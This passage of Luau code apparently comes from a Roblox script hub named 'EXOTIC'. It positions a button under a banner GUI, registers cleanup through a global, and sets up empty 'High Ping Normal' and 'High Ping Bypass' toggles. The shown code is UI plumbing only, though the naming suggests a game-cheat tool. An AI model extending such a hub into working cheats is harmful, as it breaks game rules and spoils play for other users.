		task.spawn(function()
			while gui.Parent do
				pcall(function()
					local bannerGui = parent:FindFirstChild("ExoticTopBanner")
					local banner = bannerGui and bannerGui:FindFirstChild("Banner")
					if banner and banner.Visible and banner.AbsoluteSize.X > 0 then
						btn.AnchorPoint = Vector2.new(0.5, 0)
						btn.Position = UDim2.fromOffset(
							banner.AbsolutePosition.X + banner.AbsoluteSize.X / 2,
							banner.AbsolutePosition.Y + banner.AbsoluteSize.Y + 4)
					end
					btn.Visible = true
				end)
				task.wait(0.25)
			end
		end)
		if _G.__ExoticTrackStopper then
			_G.__ExoticTrackStopper(function()
				for _, c in ipairs(conns) do pcall(function() c:Disconnect() end) end
				pcall(function() gui:Destroy() end)
			end)
		end
	end)
	if not okStats then warn("[EXOTIC Stats] " .. tostring(errStats)) end
end)
do
	toggleStates = toggleStates or {}
	toggleStates["High Ping Normal"] = false
	toggleStates["High Ping Bypass"] = false
	FeaturePostToggle = FeaturePostToggle or {}
	FeaturePostToggle["High Ping Normal"] = function() end
	FeaturePostToggle["High Ping Bypass"] = function() end
end